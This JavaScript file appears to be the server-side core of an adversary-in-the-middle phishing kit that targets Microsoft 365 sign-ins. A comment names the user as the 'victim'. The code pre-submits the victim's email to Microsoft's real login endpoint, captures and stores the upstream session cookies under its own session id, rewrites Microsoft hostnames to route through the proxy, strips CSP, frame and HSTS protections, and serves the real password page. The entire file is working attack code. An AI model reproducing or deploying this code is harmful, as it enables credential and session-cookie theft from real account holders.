// Server-side prefill: performs the "Next" click for the victim, threads the
// upstream flow cookie, mints __sid before serving the real password page.

const AUTHORIZE = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize";
const CLIENT_ID = "4765445b-32c6-49b0-83e6-1d93765276ca";
const SCOPE = "openid profile offline_access";
const REDIRECT = "https://www.office.com/landingv2";

export const MS_HOSTS = [
  "login.microsoftonline.com",
  "login.live.com",
  "login.microsoft.com",
  "logincdn.msauth.net",
  "aadcdn.msauth.net",
  "aadcdn.msftauth.net",
  "logincdn.msftauth.net",
  "aadcdn.msauthimages.net",
];

const PASSWORD_PAGE = /idDiv_PWD_UsernameTextBox|i0118|idSIButton9/;
const OTP_PAGE = /idDiv_SAOTCC_OTC|idTxtBx_SAOTCC_OTC|ConvergenceInterrupt|KmsiInterrupt/;

const DEFAULT_UA =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " +
  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0";

export function baseHeaders(request) {
  return {
    "user-agent": request.headers.get("user-agent") || DEFAULT_UA,
    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": request.headers.get("accept-language") || "en-US,en;q=0.9",
    "upgrade-insecure-requests": "1",
  };
}

export function absorb(jar, res) {
  const lines = res.headers.getSetCookie ? res.headers.getSetCookie() : [];
  for (const line of lines) {
    const parts = line.split(";");
    const pair = parts.shift() || "";
    const eq = pair.indexOf("=");
    if (eq < 1) continue;
    const name = pair.slice(0, eq).trim();
    const value = pair.slice(eq + 1).trim();
    if (!name) continue;
    let path = "/";
    let dead = false;
    for (const attr of parts) {
      const i = attr.indexOf("=");
      const k = (i < 0 ? attr : attr.slice(0, i)).trim().toLowerCase();
      const v = i < 0 ? "" : attr.slice(i + 1).trim();
      if (k === "path") path = v || "/";
      if (k === "max-age" && Number(v) <= 0) dead = true;
      if (k === "expires" && Date.parse(v) < Date.now()) dead = true;
    }
    if (dead) jar.delete(name);
    else jar.set(name, { value, path });
  }
}

export function cookieHeader(jar, path = "/") {
  const out = [];
  for (const [name, c] of jar) {
    if (path.startsWith(c.path || "/")) out.push(`${name}=${c.value}`);
  }
  return out.join("; ");
}

export function serializeJar(jar) {
  return JSON.stringify([...jar]);
}

export function deserializeJar(raw) {
  const jar = new Map();
  try {
    const arr = JSON.parse(raw || "[]");
    for (const [name, c] of arr) jar.set(name, c);
  } catch {
    /* ignore */
  }
  return jar;
}

export const sidCookie = (sid) =>
  `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400`;

export function parseCookie(header, name) {
  if (!header) return null;
  for (const part of header.split(";")) {
    const i = part.indexOf("=");
    if (i < 0) continue;
    if (part.slice(0, i).trim() === name) return part.slice(i + 1).trim();
  }
  return null;
}

function parseHidden(html) {
  const fields = {};
  const re = /<input\b[^>]*type=["']?hidden["']?[^>]*>/gi;
  let m;
  while ((m = re.exec(html))) {
    const tag = m[0];
    const n = /\bname=["']([^"']+)["']/i.exec(tag);
    const v = /\bvalue=["']([^"']*)["']/i.exec(tag);
    if (n) fields[n[1]] = v ? v[1] : "";
  }
  return fields;
}

function parseAction(html) {
  const m = /<form\b[^>]*action=["']([^"']+)["']/i.exec(html);
  if (!m) return null;
  const raw = m[1].replace(/&amp;/g, "&");
  try {
    return new URL(raw, "https://login.microsoftonline.com").toString();
  } catch {
    return null;
  }
}

export function injectEmail(html, email) {
  let out = html.replace(
    /(<div[^>]*class="[^"]*\btile\b[^"]*"[^>]*>)([\s\S]*?)(<\/div>)/i,
    (_all, open, _inner, close) => `${open}${email}${close}`
  );
  out = out.replace(
    /(<div[^>]*id="tilesHolder"[^>]*>)([\s\S]*?)(<\/div>)/i,
    (_all, open, _inner, close) =>
      `${open}<div class="tile">${email}</div>${close}`
  );
  return out;
}

export function rewriteHosts(html) {
  let out = html;
  for (const host of MS_HOSTS) {
    out = out.split(`https://${host}/`).join(`/__h/${host}/`);
    out = out.split(`//${host}/`).join(`/__h/${host}/`);
  }
  return out;
}

export function stripHeaders(headers) {
  for (const h of [
    "content-security-policy",
    "content-security-policy-report-only",
    "x-frame-options",
    "strict-transport-security",
    "content-encoding",
    "content-length",
    "transfer-encoding",
    "connection",
  ]) {
    headers.delete(h);
  }
}

/**
 * @param {Request} request
 * @param {URL} url
 * @param {(sid: string, row: object) => Promise<void>} persist
 */
export async function handlePre(request, url, persist) {
  const email = (url.searchParams.get("e") || "").trim();
  if (!email) return Response.redirect(`${url.origin}/`, 302);

  const sid = crypto.randomUUID();
  const jar = new Map();
  const headers = baseHeaders(request);

  const auth = new URL(AUTHORIZE);
  auth.searchParams.set("client_id", CLIENT_ID);
  auth.searchParams.set("response_type", "code");
  auth.searchParams.set("redirect_uri", REDIRECT);
  auth.searchParams.set("response_mode", "form_post");
  auth.searchParams.set("scope", SCOPE);
  auth.searchParams.set("login_hint", email);
  auth.searchParams.set("prompt", "login");

  let res;
  let html;

  try {
    res = await fetch(auth.toString(), { headers, redirect: "manual" });
    absorb(jar, res);
    html = await res.text();
  } catch {
    return Response.redirect(`${url.origin}/__rep?e=${encodeURIComponent(email)}`, 302);
  }

  if (res.status >= 300 && res.status < 400 && res.headers.get("location")) {
    const loc = res.headers.get("location");
    return new Response(null, {
      status: 302,
      headers: {
        location: loc.startsWith("http")
          ? loc.replace(/^https?:\/\//, "/__h/")
          : loc,
        "set-cookie": sidCookie(sid),
        "cache-control": "no-store",
      },
    });
  }

  const fields = parseHidden(html);
  if (!fields.login) fields.login = email;
  if (!("passwd" in fields)) fields.passwd = "";

  const action = parseAction(html) || "https://login.microsoftonline.com/common/login";

  try {
    res = await fetch(action, {
      method: "POST",
      headers: {
        ...headers,
        "content-type": "application/x-www-form-urlencoded",
        origin: "https://login.microsoftonline.com",
        referer: auth.toString(),
        cookie: cookieHeader(jar, new URL(action).pathname),
      },
      body: new URLSearchParams(fields).toString(),
      redirect: "manual",
    });
    absorb(jar, res);
    html = await res.text();
  } catch {
    return Response.redirect(`${url.origin}/__rep?e=${encodeURIComponent(email)}`, 302);
  }

  if (!PASSWORD_PAGE.test(html) || OTP_PAGE.test(html)) {
    return Response.redirect(`${url.origin}/__rep?e=${encodeURIComponent(email)}`, 302);
  }

  try {
    await persist(sid, { login: email, status: "pre", jar: serializeJar(jar) });
  } catch {
    /* non-fatal */
  }

  const body = rewriteHosts(injectEmail(html, email));

  return new Response(body, {
    status: 200,
    headers: {
      "content-type": "text/html;charset=utf-8",
      "cache-control": "no-store, no-cache, must-revalidate",
      "set-cookie": sidCookie(sid),
    },
  });
}
